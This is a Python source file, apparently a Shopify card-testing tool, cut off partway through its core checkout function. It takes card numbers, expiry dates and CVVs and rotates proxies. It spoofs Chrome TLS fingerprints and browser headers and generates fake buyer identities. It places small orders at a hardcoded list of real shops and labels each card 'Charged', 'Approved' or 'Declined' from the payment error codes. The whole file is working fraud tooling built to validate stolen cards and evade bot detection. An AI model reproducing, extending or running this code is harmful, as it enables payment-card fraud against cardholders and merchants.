import asyncio
import random
import time as _time
import re
import os
import json
import concurrent.futures
from datetime import datetime
from urllib.parse import urlparse, quote
from typing import Optional, List

import httpx
from fastapi import FastAPI, HTTPException, Depends, Header
from fastapi.middleware.cors import CORSMiddleware
from fastapi.responses import FileResponse
from fastapi.staticfiles import StaticFiles
from pydantic import BaseModel

from curl_cffi.requests import AsyncSession as _CurlAsyncSession

# ─────────────────────────────────────────────────────────────────────
# CONFIG
# ─────────────────────────────────────────────────────────────────────
DEFAULT_SITE_URLS = [
    "https://theatticankeny.myshopify.com",
    "https://westminster-bakers-co.myshopify.com",
    "https://paylessforretail.myshopify.com",
    "https://gangster-choppers.myshopify.com",
    "https://crownandbranch.myshopify.com",
    "https://test-ace-electronics.myshopify.com",
    "https://vrd-retail.myshopify.com",
    "https://lifestylespectrumshop.myshopify.com",
    "https://sammieskin.myshopify.com",
    "https://teamerhub.myshopify.com",
    "https://smarties-candy.myshopify.com",
    "https://the-pup-md.myshopify.com",
    "https://ameridown.myshopify.com",
    "https://theposhshopco.myshopify.com",
    "https://eurospaaromatics.myshopify.com"
]

def _load_sites() -> List[str]:
    sites_file = os.path.join(os.path.dirname(__file__), "sites.txt")
    loaded = []
    if os.path.exists(sites_file):
        try:
            with open(sites_file, "r", encoding="utf-8", errors="ignore") as f:
                for line in f:
                    s = line.strip()
                    if s:
                        if not s.startswith("http://") and not s.startswith("https://"):
                            s = "https://" + s
                        loaded.append(s)
        except Exception as e:
            print(f"[sites] Error reading sites.txt: {e}")
    if loaded:
        print(f"[sites] Loaded {len(loaded)} sites from sites.txt")
        return loaded
    print(f"[sites] Fallback to hardcoded {len(DEFAULT_SITE_URLS)} sites")
    return DEFAULT_SITE_URLS

SITE_URLS = _load_sites()
PROXY_FILE  = os.path.join(os.path.dirname(__file__), "pro.txt")
STATIC_DIR  = os.path.join(os.path.dirname(__file__), "static")
MAX_CONCURRENT = int(os.environ.get("MAX_CONCURRENT", 5))

# ─────────────────────────────────────────────────────────────────────
# CURL_CFFI — dynamic profile detection
# ─────────────────────────────────────────────────────────────────────
_CANDIDATE_PROFILES = [
    "chrome136", "chrome135", "chrome133a", "chrome131",
    "chrome130", "chrome128", "chrome127", "chrome124",
    "chrome123", "chrome120",
]

def _detect_profiles() -> list:
    from curl_cffi.requests import Session as _CurlSession
    ok = []
    for p in _CANDIDATE_PROFILES:
        try:
            s = _CurlSession(impersonate=p)
            ok.append(p)
        except Exception:
            pass
    result = ok or ["chrome120"]
    print(f"[curl_cffi] profiles available: {result}")
    return result

_CURL_PROFILES = _detect_profiles()

# ─────────────────────────────────────────────────────────────────────
# CHROME BUILDS & BRAND STRINGS
# ─────────────────────────────────────────────────────────────────────
_CHROME_BUILDS = {
    "136": "136.0.7103.93",
    "135": "135.0.7049.115",
    "133": "133.0.6943.126",
    "131": "131.0.6778.85",
    "130": "130.0.6723.91",
    "128": "128.0.6613.84",
    "127": "127.0.6533.72",
    "124": "124.0.6367.118",
    "123": "123.0.6312.86",
    "120": "120.0.6099.109",
}

_CHROME_BRANDS = {
    "136": ('"Chromium";v="136", "Google Chrome";v="136", "Not.A/Brand";v="99"',
            '"Chromium";v="136.0.7103.93", "Google Chrome";v="136.0.7103.93", "Not.A/Brand";v="99.0.0.0"'),
    "135": ('"Google Chrome";v="135", "Chromium";v="135", "Not-A.Brand";v="8"',
            '"Google Chrome";v="135.0.7049.115", "Chromium";v="135.0.7049.115", "Not-A.Brand";v="8.0.0.0"'),
    "133": ('"Not?A_Brand";v="99", "Google Chrome";v="133", "Chromium";v="133"',
            '"Not?A_Brand";v="99.0.0.0", "Google Chrome";v="133.0.6943.126", "Chromium";v="133.0.6943.126"'),
    "131": ('"Google Chrome";v="131", "Chromium";v="131", "Not_A Brand";v="24"',
            '"Google Chrome";v="131.0.6778.85", "Chromium";v="131.0.6778.85", "Not_A Brand";v="24.0.0.0"'),
    "130": ('"Chromium";v="130", "Google Chrome";v="130", "Not:A-Brand";v="8"',
            '"Chromium";v="130.0.6723.91", "Google Chrome";v="130.0.6723.91", "Not:A-Brand";v="8.0.0.0"'),
    "128": ('"Chromium";v="128", "Google Chrome";v="128", "Not-A.Brand";v="24"',
            '"Chromium";v="128.0.6613.84", "Google Chrome";v="128.0.6613.84", "Not-A.Brand";v="24.0.0.0"'),
    "127": ('"Not)A;Brand";v="99", "Google Chrome";v="127", "Chromium";v="127"',
            '"Not)A;Brand";v="99.0.0.0", "Google Chrome";v="127.0.6533.72", "Chromium";v="127.0.6533.72"'),
    "124": ('"Chromium";v="124", "Google Chrome";v="124", "Not-A.Brand";v="99"',
            '"Chromium";v="124.0.6367.118", "Google Chrome";v="124.0.6367.118", "Not-A.Brand";v="99.0.0.0"'),
    "123": ('"Google Chrome";v="123", "Not:A-Brand";v="8", "Chromium";v="123"',
            '"Google Chrome";v="123.0.6312.86", "Not:A-Brand";v="8.0.0.0", "Chromium";v="123.0.6312.86"'),
    "120": ('"Not_A Brand";v="8", "Chromium";v="120", "Google Chrome";v="120"',
            '"Not_A Brand";v="8.0.0.0", "Chromium";v="120.0.6099.109", "Google Chrome";v="120.0.6099.109"'),
}

# Map curl_cffi profile name → Chrome major version
_PROFILE_TO_VER = {
    "chrome136": "136", "chrome135": "135", "chrome133a": "133",
    "chrome131": "131", "chrome130": "130", "chrome128": "128",
    "chrome127": "127", "chrome124": "124", "chrome123": "123", "chrome120": "120",
}

# ─────────────────────────────────────────────────────────────────────
# USER AGENT POOLS — expanded
# ─────────────────────────────────────────────────────────────────────
_MAC_OS_VERSIONS = [
    "10_15_7", "11_0", "12_0", "12_6", "13_0", "13_5", "14_0", "14_4", "14_5",
]
_ANDROID_DEVICES = [
    "SM-S918B",    # Samsung S23 Ultra
    "SM-S928B",    # Samsung S24 Ultra
    "SM-S926B",    # Samsung S24+
    "SM-G998B",    # Samsung S21 Ultra
    "SM-G991B",    # Samsung S21
    "SM-A546B",    # Samsung A54
    "SM-A736B",    # Samsung A53 5G
    "Pixel 7 Pro",
    "Pixel 7",
    "Pixel 8 Pro",
    "Pixel 8",
    "Pixel 6 Pro",
    "23049PCD8G",  # Xiaomi 13 Pro
    "22081212UG",  # Xiaomi 12 Pro
    "CPH2451",     # OPPO Find X6 Pro
    "V2309A",      # vivo X90 Pro
]
_ANDROID_VERSIONS = ["13", "14", "15"]

def _build_ua_pools():
    wins, macs, droids = [], [], []
    # Only generate UAs for versions that are actually supported by local curl_cffi
    supported_versions = [_PROFILE_TO_VER.get(p) for p in _CURL_PROFILES if _PROFILE_TO_VER.get(p)]
    for ver, build in _CHROME_BUILDS.items():
        if ver not in supported_versions:
            continue
        wins.append(f"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{build} Safari/537.36")
        for mac in _MAC_OS_VERSIONS:
            macs.append(f"Mozilla/5.0 (Macintosh; Intel Mac OS X {mac}) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{build} Safari/537.36")
        for device in _ANDROID_DEVICES:
            av = random.choice(_ANDROID_VERSIONS)
            droids.append(f"Mozilla/5.0 (Linux; Android {av}; {device}) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{build} Mobile Safari/537.36")
    if not wins:
        # Fallback if no version match
        ver, build = "136", _CHROME_BUILDS["136"]
        wins.append(f"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{build} Safari/537.36")
    return wins, macs, droids

_WIN_UAS, _MAC_UAS, _DROID_UAS = _build_ua_pools()
_ALL_UAS = _WIN_UAS + _MAC_UAS + _DROID_UAS
print(f"[ua] pool size: {len(_ALL_UAS)} user agents")

_ACCEPT_LANGS = [
    "en-US,en;q=0.9", "en-US,en;q=0.9,es;q=0.8", "en-US,en;q=0.9,fr;q=0.8",
    "en-US,en;q=0.9,de;q=0.8", "en-GB,en;q=0.9", "en-GB,en;q=0.9,fr;q=0.8",
    "en-CA,en;q=0.9,fr;q=0.8", "en-AU,en;q=0.9",
]
_ACCEPTS = [
    "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8",
    "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
    "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7",
]
_VIEWPORTS = [
    "1920x1080", "2560x1440", "1366x768", "1536x864", "1440x900",
    "1280x720", "3840x2160", "1600x900", "1680x1050", "1280x800",
]

_FALLBACK_UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/136.0.7103.93 Safari/537.36"
_RE_CHROME_VER = re.compile(r'Chrome/(\d+)')

_HEADER_FILTER_FULL  = frozenset({"user-agent","accept","accept-language","accept-encoding","sec-ch-ua","sec-ch-ua-mobile","sec-ch-ua-platform","sec-ch-ua-full-version-list","sec-fetch-dest","sec-fetch-mode","sec-fetch-site","sec-fetch-user","upgrade-insecure-requests","cache-control","connection","priority"})
_HEADER_FILTER_SMALL = frozenset({"user-agent","accept","accept-language","sec-ch-ua","sec-ch-ua-mobile","sec-ch-ua-platform"})

# ─────────────────────────────────────────────────────────────────────
# HTTP CLIENT — curl_cffi Chrome TLS
# ─────────────────────────────────────────────────────────────────────
_NETWORK_ERRORS = (
    httpx.RemoteProtocolError, httpx.ConnectError, httpx.ReadTimeout,
    httpx.ProxyError, httpx.ConnectTimeout, httpx.WriteTimeout,
    httpx.TimeoutException, ConnectionResetError, ConnectionAbortedError, OSError,
)
try:
    from curl_cffi.requests.errors import RequestsError as _CurlErr
    _NETWORK_ERRORS = _NETWORK_ERRORS + (_CurlErr,)
except ImportError:
    pass


class _CurlWrap:
    def __init__(self, s): self._s = s

    @staticmethod
    def _clean(h):
        return {k: v.encode("ascii", errors="ignore").decode("ascii") if isinstance(v, str) else v for k, v in h.items()} if h else h

    async def get(self, url, **kw):
        if "headers" in kw: kw["headers"] = self._clean(kw["headers"])
        return await self._s.get(url, **kw)

    async def post(self, url, **kw):
        if "headers" in kw: kw["headers"] = self._clean(kw["headers"])
        return await self._s.post(url, **kw)

    async def __aenter__(self): return self
    async def __aexit__(self, *a): await self._s.close()


def _make_client(proxy_url=None, timeout=30.0, chrome_version=None):
    # Pick a profile that matches the Chrome version, or pick best available
    if chrome_version:
        for p in _CURL_PROFILES:
            if _PROFILE_TO_VER.get(p) == chrome_version:
                profile = p
                break
        else:
            profile = random.choice(_CURL_PROFILES)
    else:
        profile = random.choice(_CURL_PROFILES)

    kw = {"allow_redirects": True, "timeout": timeout, "verify": False}
    if proxy_url:
        kw["proxy"] = proxy_url

    try:
        s = _CurlAsyncSession(impersonate=profile, **kw)
    except Exception:
        # Fallback to the first detected working profile
        fallback_profile = _CURL_PROFILES[0] if _CURL_PROFILES else "chrome136"
        s = _CurlAsyncSession(impersonate=fallback_profile, **kw)
    return _CurlWrap(s)


# ─────────────────────────────────────────────────────────────────────
# FINGERPRINT GENERATOR
# ─────────────────────────────────────────────────────────────────────
def _fingerprint():
    ua = random.choice(_ALL_UAS)
    m  = _RE_CHROME_VER.search(ua)
    ver = m.group(1) if m else "136"
    ch_ua, ch_ua_full = _CHROME_BRANDS.get(ver, _CHROME_BRANDS["136"])
    if "Android" in ua or "Mobile" in ua:
        platform, mobile = '"Android"', "?1"
    elif "Macintosh" in ua:
        platform, mobile = '"macOS"', "?0"
    else:
        platform, mobile = '"Windows"', "?0"
    fp = {
        "_chrome_ver": ver,
        "User-Agent": ua,
        "Accept-Language": random.choice(_ACCEPT_LANGS),
        "Accept": random.choice(_ACCEPTS),
        "Accept-Encoding": "gzip, deflate, br, zstd",
        "Sec-Fetch-Dest": "document", "Sec-Fetch-Mode": "navigate",
        "Sec-Fetch-Site": "none", "Sec-Fetch-User": "?1",
        "Upgrade-Insecure-Requests": "1", "Cache-Control": "max-age=0",
        "Connection": "keep-alive", "Priority": "u=0, i",
        "viewport": random.choice(_VIEWPORTS), "screen-depth": random.choice(["24","32"]),
        "Sec-Ch-Ua": ch_ua, "Sec-Ch-Ua-Mobile": mobile, "Sec-Ch-Ua-Platform": platform,
    }
    if random.random() < 0.5: fp["Sec-Ch-Ua-Full-Version-List"] = ch_ua_full
    if random.random() < 0.2: fp["DNT"] = "1"
    return fp


# ─────────────────────────────────────────────────────────────────────
# PROXY MANAGEMENT
# ─────────────────────────────────────────────────────────────────────
_proxy_list:      List[str] = []
_proxy_loaded_at: float = 0.0
_PROXY_RELOAD    = 60.0


def _fmt_proxy(s: str) -> Optional[str]:
    if not s or not s.strip(): return None
    s = s.strip()
    if s.startswith(("http://","https://","socks4://","socks5://")): return s
    if "@" in s:
        auth, hp = s.split("@", 1); return f"http://{auth}@{hp}"
    parts = s.split(":")
    if len(parts) >= 4 and parts[1].isdigit():
        h,p,u,pw = parts[0],parts[1],":".join(parts[2:-1]),parts[-1]
        return f"http://{quote(u,safe='')}:{quote(pw,safe='')}@{h}:{p}"
    if len(parts) == 2 and parts[1].isdigit(): return f"http://{parts[0]}:{parts[1]}"
    return None


def _load_proxies() -> List[str]:
    global _proxy_list, _proxy_loaded_at
    now = _time.time()
    if now - _proxy_loaded_at < _PROXY_RELOAD and _proxy_list:
        return _proxy_list
    proxies = []
    if os.path.exists(PROXY_FILE):
        with open(PROXY_FILE, "r", encoding="utf-8", errors="ignore") as f:
            for line in f:
                p = _fmt_proxy(line.strip())
                if p: proxies.append(p)
    _proxy_list = proxies
    _proxy_loaded_at = now
    print(f"[proxy] loaded {len(proxies)} proxies")
    return proxies


def _pick_proxy() -> Optional[str]:
    proxies = _load_proxies()
    return random.choice(proxies) if proxies else None


# ─────────────────────────────────────────────────────────────────────
# RANDOM USER INFO
# ─────────────────────────────────────────────────────────────────────
_ADDRS = (
    {"add1":"123 Main St","city":"Portland","state_short":"ME","zip":"04101"},
    {"add1":"1200 Market St","city":"Wilmington","state_short":"DE","zip":"19801"},
    {"add1":"88 Broad St","city":"Burlington","state_short":"VT","zip":"05401"},
    {"add1":"77 Park Ave","city":"Nashua","state_short":"NH","zip":"03060"},
    {"add1":"55 Hope St","city":"Providence","state_short":"RI","zip":"02906"},
    {"add1":"42 College St","city":"New Haven","state_short":"CT","zip":"06510"},
    {"add1":"101 Federal St","city":"Boston","state_short":"MA","zip":"02110"},
    {"add1":"1425 Broadway","city":"New York","state_short":"NY","zip":"10018"},
    {"add1":"350 5th Ave","city":"New York","state_short":"NY","zip":"10118"},
    {"add1":"1600 Vine St","city":"Los Angeles","state_short":"CA","zip":"90028"},
    {"add1":"8500 Beverly Blvd","city":"Los Angeles","state_short":"CA","zip":"90048"},
    {"add1":"233 S Wacker Dr","city":"Chicago","state_short":"IL","zip":"60606"},
    {"add1":"100 Peachtree St","city":"Atlanta","state_short":"GA","zip":"30303"},
    {"add1":"701 Brickell Ave","city":"Miami","state_short":"FL","zip":"33131"},
    {"add1":"200 S Orange Ave","city":"Orlando","state_short":"FL","zip":"32801"},
    {"add1":"1201 3rd Ave","city":"Seattle","state_short":"WA","zip":"98101"},
    {"add1":"2000 McKinney Ave","city":"Dallas","state_short":"TX","zip":"75201"},
    {"add1":"500 Main St","city":"Houston","state_short":"TX","zip":"77002"},
    {"add1":"750 E Pratt St","city":"Baltimore","state_short":"MD","zip":"21202"},
    {"add1":"1100 Wilson Blvd","city":"Arlington","state_short":"VA","zip":"22209"},
)
_FIRST  = ("John","Emily","Alex","Sarah","Michael","Jessica","David","Lisa","James","Jennifer","Robert","Amanda","Daniel","Ashley","Matthew","Megan","Andrew","Lauren","Ryan","Rachel","Noah","Olivia","Liam","Emma","Mason","Ava","Lucas","Mia","Carter","Grace")
_LAST   = ("Smith","Johnson","Williams","Brown","Garcia","Miller","Davis","Martinez","Anderson","Taylor","Thomas","Jackson","White","Harris","Clark","Lewis","Robinson","Walker","Young","Allen","King","Wright","Scott","Green","Baker","Adams","Nelson","Hill","Campbell","Mitchell")
_DOMAINS= ("gmail.com","yahoo.com","outlook.com","icloud.com","hotmail.com","protonmail.com","live.com","me.com","comcast.net","att.net")
_PHONES = ("2025550199","3105551234","4155559876","6175550123","9718081573","2125559999","7735551212","4085556789","5035559012","6025553456","7025557890","8015551234","2145555678","3035559012","4045553456")


def _rand_info():
    a = random.choice(_ADDRS)
    fn, ln = random.choice(_FIRST), random.choice(_LAST)
    d = random.choice(_DOMAINS)
    f = random.randint(0,3)
    if f==0:   em = f"{fn.lower()}.{ln.lower()}{random.randint(1,9999)}@{d}"
    elif f==1: em = f"{fn.lower()}{ln.lower()}{random.randint(10,999)}@{d}"
    elif f==2: em = f"{fn.lower()[0]}{ln.lower()}{random.randint(1,99)}@{d}"
    else:      em = f"{ln.lower()}.{fn.lower()}{random.randint(1,999)}@{d}"
    return {"fname":fn,"lname":ln,"email":em,"phone":random.choice(_PHONES),**a}


# ─────────────────────────────────────────────────────────────────────
# HTML HELPERS / REGEX
# ─────────────────────────────────────────────────────────────────────
_RE_SESSION_TOKEN    = re.compile(r'name="serialized-sessionToken"\s+content="&quot;([^"]+)&quot;"')
_RE_DELIV_LINE_1     = re.compile(r'"deliveryLineStableId"\s*:\s*"([^"]+)"')
_RE_DELIV_LINE_2     = re.compile(r'"deliveryGroupStableId"\s*:\s*"([^"]+)"')
_RE_DELIV_LINE_4     = re.compile(r'deliveryLines&quot;:\[\{&quot;stableId&quot;:&quot;([^&]+)&quot;')
_RE_DELIV_LINE_5     = re.compile(r'"deliveryLines"\s*:\s*\[\s*\{\s*"stableId"\s*:\s*"([^"]+)"')
_RE_DELIV_METHOD     = re.compile(r'deliveryMethodTypes&quot;:\[&quot;([^&]+)&quot;')
_RE_DELIV_METHOD_2   = re.compile(r'"deliveryMethodTypes"\s*:\s*\[\s*"([^"]+)"')
_RE_DELIV_STRATEGY   = re.compile(r'"selectedDeliveryStrategy"\s*:\s*\{\s*"handle"\s*:\s*"([^"]+)"')


def _between(s, a, b):
    i = s.find(a)
    if i == -1: return ""
    i += len(a)
    j = s.find(b, i)
    return s[i:j] if j != -1 else ""


def _deliv_line_id(html):
    if not html: return None
    v = _between(html,'deliveryLineStableId&quot;:&quot;','&quot;')
    if v: return v
    v = _between(html,'deliveryGroupStableId&quot;:&quot;','&quot;')
    if v: return v
    for p in (_RE_DELIV_LINE_1,_RE_DELIV_LINE_2,_RE_DELIV_LINE_4,_RE_DELIV_LINE_5):
        m = p.search(html)
        if m: return m.group(1)
    return None


def _needs_shipping(html):
    if not html: return None
    m = _RE_DELIV_METHOD.search(html) or _RE_DELIV_METHOD_2.search(html)
    if m: return m.group(1) != "NONE"
    if 'requiresShipping&quot;:false' in html or '"requiresShipping":false' in html: return False
    if 'requiresShipping&quot;:true'  in html or '"requiresShipping":true'  in html: return True
    return None


def _deliv_strategy(html):
    if not html: return None
    v = _between(html,'selectedDeliveryStrategy&quot;:{&quot;handle&quot;:&quot;','&quot;')
    if v: return v
    m = _RE_DELIV_STRATEGY.search(html)
    return m.group(1) if m else None


def _build_delivery(stable_id, dl_id, add1, city, zip_code, fname, lname, state_short, phone,
                    destination_changed=True, delivery_option_handle=None,
                    requires_shipping=True, delivery_strategy_handle=None):
    if not requires_shipping:
        line = {"selectedDeliveryStrategy":{"deliveryStrategyMatchingConditions":{"estimatedTimeInTransit":{"any":True},"shipments":{"any":True}},"options":{}},"targetMerchandiseLines":{"lines":[{"stableId":stable_id}]},"deliveryMethodTypes":["NONE"],"expectedTotalPrice":{"any":True},"destinationChanged":False}
        if dl_id: line["stableId"] = dl_id
        return {"deliveryLines":[line],"noDeliveryRequired":[],"useProgressiveRates":False,"prefetchShippingRatesStrategy":None}
    strategy = {"deliveryStrategyMatchingConditions":{"estimatedTimeInTransit":{"any":True},"shipments":{"any":True}},"options":{}}
    if delivery_option_handle:
        strategy = {"selectedDeliveryOptions":[{"handle":delivery_option_handle}],"deliveryStrategyMatchingConditions":{"estimatedTimeInTransit":{"any":True},"shipments":{"any":True}},"options":{}}
    addr = {"address1":add1,"address2":"","city":city,"countryCode":"US","postalCode":zip_code,"company":"","firstName":fname,"lastName":lname,"zoneCode":state_short,"phone":phone}
    line = {"selectedDeliveryStrategy":strategy,"targetMerchandiseLines":{"lines":[{"stableId":stable_id}]},"destination":{"streetAddress":addr},"deliveryMethodTypes":["SHIPPING"],"expectedTotalPrice":{"any":True},"destinationChanged":destination_changed}
    if dl_id: line["stableId"] = dl_id
    return {"deliveryLines":[line],"noDeliveryRequired":[],"useProgressiveRates":False,"prefetchShippingRatesStrategy":None}


# ─────────────────────────────────────────────────────────────────────
# PRODUCTS CACHE (60s TTL)
# ─────────────────────────────────────────────────────────────────────
_pcache: dict = {}
_PCACHE_TTL = 60


def _get_pc(site): e = _pcache.get(site); return e["d"] if e and _time.time()-e["ts"]<_PCACHE_TTL else None
def _set_pc(site, d):
    _pcache[site] = {"d":d,"ts":_time.time()}
    if len(_pcache) > 200:
        now = _time.time()
        for k in [k for k,v in _pcache.items() if now-v["ts"]>_PCACHE_TTL]: _pcache.pop(k,None)


# ─────────────────────────────────────────────────────────────────────
# GRAPHQL QUERIES
# ─────────────────────────────────────────────────────────────────────
_SUBMIT_Q = "mutation SubmitForCompletion($input:NegotiationInput!,$attemptToken:String!,$metafields:[MetafieldInput!],$postPurchaseInquiryResult:PostPurchaseInquiryResultCode,$analytics:AnalyticsInput){submitForCompletion(input:$input attemptToken:$attemptToken metafields:$metafields postPurchaseInquiryResult:$postPurchaseInquiryResult analytics:$analytics){...on SubmitSuccess{receipt{...RD __typename}__typename}...on SubmitAlreadyAccepted{receipt{...RD __typename}__typename}...on SubmitFailed{reason __typename}...on SubmitRejected{errors{...on NegotiationError{code localizedMessage __typename}__typename}__typename}...on Throttled{pollAfter pollUrl queueToken __typename}...on CheckpointDenied{redirectUrl __typename}...on SubmittedForCompletion{receipt{...RD __typename}__typename}__typename}}fragment RD on Receipt{...on ProcessedReceipt{id token __typename}...on ProcessingReceipt{id pollDelay __typename}...on ActionRequiredReceipt{id __typename}...on FailedReceipt{id processingError{...on PaymentFailed{code messageUntranslated __typename}__typename}__typename}__typename}"
_POLL_Q   = "query PollForReceipt($receiptId:ID!,$sessionToken:String!){receipt(receiptId:$receiptId,sessionInput:{sessionToken:$sessionToken}){...RD __typename}}fragment RD on Receipt{...on ProcessedReceipt{id token redirectUrl orderIdentity{buyerIdentifier id __typename}__typename}...on ProcessingReceipt{id pollDelay __typename}...on ActionRequiredReceipt{id action{...on CompletePaymentChallenge{offsiteRedirect url __typename}__typename}__typename}...on FailedReceipt{id processingError{...on PaymentFailed{code messageUntranslated hasOffsitePaymentMethod __typename}__typename}__typename}__typename}"

_APPROVAL_CODES = {"PAYMENTS_CREDIT_CARD_BASE_INSUFFICIENT_FUNDS","PAYMENTS_CREDIT_CARD_BASE_INVALID_CVC","PAYMENTS_CREDIT_CARD_BASE_EXPIRED","INSUFFICIENT_FUNDS","INVALID_CVC","EXPIRED_CARD","INCORRECT_CVC"}
_DECLINE_CODES  = {"PAYMENTS_CREDIT_CARD_BASE_STOLEN_CARD","PAYMENTS_CREDIT_CARD_BASE_LOST_CARD","PAYMENTS_CREDIT_CARD_BASE_FRAUDULENT","PAYMENTS_CREDIT_CARD_BASE_GENERIC_DECLINE","PAYMENTS_CREDIT_CARD_BASE_DO_NOT_HONOR","PAYMENTS_CREDIT_CARD_BASE_PICKUP_CARD","PAYMENTS_CREDIT_CARD_BASE_INVALID_NUMBER","PAYMENTS_CREDIT_CARD_BASE_INVALID_EXPIRY","PAYMENTS_CREDIT_CARD_BASE_CALL_ISSUER","GENERIC_ERROR"}
_SITE_CODES     = {"BUYER_IDENTITY_CURRENCY_NOT_SUPPORTED_BY_SHOP","PAYMENTS_PROPOSED_GATEWAY_UNAVAILABLE","PAYMENTS_INVALID_GATEWAY_FOR_DEVELOPMENT_STORE","DELIVERY_NO_DELIVERY_STRATEGY_AVAILABLE","DELIVERY_NO_DELIVERY_STRATEGY_AVAILABLE_FOR_MERCHANDISE_LINE","REQUIRED_ARTIFACTS_UNAVAILABLE","WAITING_PENDING_TERMS"}


def _classify(rec, title, price):
    tn = rec.get("__typename","")
    if tn == "ProcessedReceipt" or rec.get("orderIdentity"):
        return {"status":"Charged","message":"CARD CHARGED","order_id":rec.get("orderIdentity",{}).get("id"),"product":title,"price":price}
    if tn == "ActionRequiredReceipt":
        return {"status":"Approved","message":"3DS Required","error_code":"3DS_REQUIRED","product":title,"price":price}
    if tn == "FailedReceipt":
        err  = rec.get("processingError",{}) or {}
        code = err.get("code","UNKNOWN")
        gw   = err.get("messageUntranslated","") or None
        if code == "CAPTCHA_REQUIRED":
            return {"status":"Error","message":"CAPTCHA Required","error_code":"CAPTCHA_REQUIRED","product":title,"price":price}
        if code in _APPROVAL_CODES or any(k in code for k in ("INSUFFICIENT","CVC","CVV","EXPIRED")):
            return {"status":"Approved","message":"Card approved by gateway","error_code":code,"gateway_message":gw,"product":title,"price":price}
        return {"status":"Declined","message":"Card declined","error_code":code,"gateway_message":gw,"product":title,"price":price}
    return None


async def _poll(session, gql_url, receipt_id, stok, gh, title, price):
    for i in range(8):
        await asyncio.sleep(min(0.25 + i*0.06, 0.7))
        r = await session.post(gql_url, headers=gh, json={"query":_POLL_Q,"variables":{"receiptId":receipt_id,"sessionToken":stok},"operationName":"PollForReceipt"})
        if r.status_code != 200: continue
        rec = r.json().get("data",{}).get("receipt",{}) or {}
        c = _classify(rec, title, price)
        if c: return c
    return {"status":"Error","message":"Poll timeout","product":title,"price":price}


# ─────────────────────────────────────────────────────────────────────
# CORE CHECK
# ─────────────────────────────────────────────────────────────────────
async def _do_check(session, site, cc, mon, year, cvv, fp, proxy_url=None):
    ua  = fp.get("User-Agent", _FALLBACK_UA)
    ph  = {k:v for k,v in fp.items() if k.lower() in _HEADER_FILTER_FULL}
    ph.setdefault("User-Agent", ua)

    try: await session.get(site, headers={**ph,"Sec-Fetch-Dest":"document","Sec-Fetch-Mode":"navigate","Sec-Fetch-Site":"none","Sec-Fetch-User":"?1"}); await asyncio.sleep(random.uniform(0.3,0.9))
    except: pass

    cached = _get_pc(site)
    if cached:
        products = cached
    else:
        r = await session.get(site+"/products.json", headers=ph)
        if r.status_code != 200: return {"status":"Error","message":f"Products HTTP {r.status_code}"}
        try: products = r.json().get("products") or []
        except: return {"status":"Error","message":"Products page not JSON"}
        if products: _set_pc(site, products)
    if not products: return {"status":"Error","message":"No products found"}

    lp = lpr = lv = None
    for p in products:
        title = p.get("title", "")
        if "Distressed American Flag" in title:
            for v in (p.get("variants") or []):
                av = v.get("available", True)
                if isinstance(av, str): av = av.lower() in ("true", "1", "yes")
                if not av: continue
                lpr, lv = p, v
                break
            if lpr:
                break

    if not lpr:
        for p in products:
            for v in (p.get("variants") or []):
                av = v.get("available",True)
                if isinstance(av,str): av = av.lower() in ("true","1","yes")
                if not av: continue
                try: pv = float(str(v.get("price","0")).replace("$","").replace(",",""))
                except: continue
                if pv < 10.0 or pv > 40.0: continue
                if lp is None or pv < lp: lp,lpr,lv = pv,p,v
    if not lpr: return {"status":"Error","message":"No available products in $10–$40 range"}

    handle = lpr["handle"]; vid = lv["id"]; price = lv["price"]; title = lpr["title"]

    await asyncio.sleep(random.uniform(0.4,1.2))
    bh = {**ph,"Referer":site+"/","Sec-Fetch-Dest":"document","Sec-Fetch-Mode":"navigate","Sec-Fetch-Site":"same-origin","Sec-Fetch-User":"?1"}
    try: await session.get(f"{site}/collections/all", headers=bh); await asyncio.sleep(random.uniform(0.3,0.8))
    except: pass
    bh["Referer"] = f"{site}/collections/all"
    try: await session.get(f"{site}/products/{handle}", headers=bh)
    except: pass
    await asyncio.sleep(random.uniform(0.5,1.5))

    ch = {**ph,"Referer":f"{site}/products/{handle}","Sec-Fetch-Dest":"empty","Sec-Fetch-Mode":"cors","Sec-Fetch-Site":"same-origin","content-type":"application/x-www-form-urlencoded","origin":site,"X-Requested-With":"XMLHttpRequest"}
    ch.pop("Sec-Fetch-User",None); ch.pop("Upgrade-Insecure-Requests",None)
    r = await session.post(site+"/cart/add.js", headers=ch, data={"id":str(vid),"quantity":"1","form_type":"product"})
    if r.status_code != 200: return {"status":"Error","message":"Cart add failed"}
    await asyncio.sleep(random.uniform(0.3,0.8))
    try: cart = (await session.get(f"{site}/cart.js", headers=ch)).json()
    except: return {"status":"Error","message":"Cart JSON parse failed"}
    token = cart.get("token")
    if not token: return {"status":"Error","message":"No cart token"}
    await asyncio.sleep(random.uniform(0.5,1.2))

    coh = {"User-Agent":ua,"Accept":"text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8","Accept-Language":fp.get("Accept-Language","en-US,en;q=0.9"),"Accept-Encoding":"gzip, deflate, br, zstd","content-type":"application/x-www-form-urlencoded","origin":site,"referer":f"{site}/cart","Sec-Fetch-Dest":"document","Sec-Fetch-Mode":"navigate","Sec-Fetch-Site":"same-origin","Sec-Fetch-User":"?1","Upgrade-Insecure-Requests":"1","Cache-Control":"max-age=0","Connection":"keep-alive"}
    for k in ("Sec-Ch-Ua","Sec-Ch-Ua-Mobile","Sec-Ch-Ua-Platform","Sec-Ch-Ua-Full-Version-List"):
        if k in fp: coh[k] = fp[k]
    try: co_r = await session.post(f"{site}/cart", headers=coh, data={"checkout":"","updates[]":"1"})
    except _NETWORK_ERRORS as e: return {"status":"Error","message":f"Network: {type(e).__name__}"}
    co_url = str(co_r.url); html = co_r.text
    m = _RE_SESSION_TOKEN.search(html)
    stok = m.group(1) if m else None
    if not stok: return {"status":"Error","message":"Checkout session failed"}

    qtok  = _between(html,'queueToken&quot;:&quot;','&quot;')
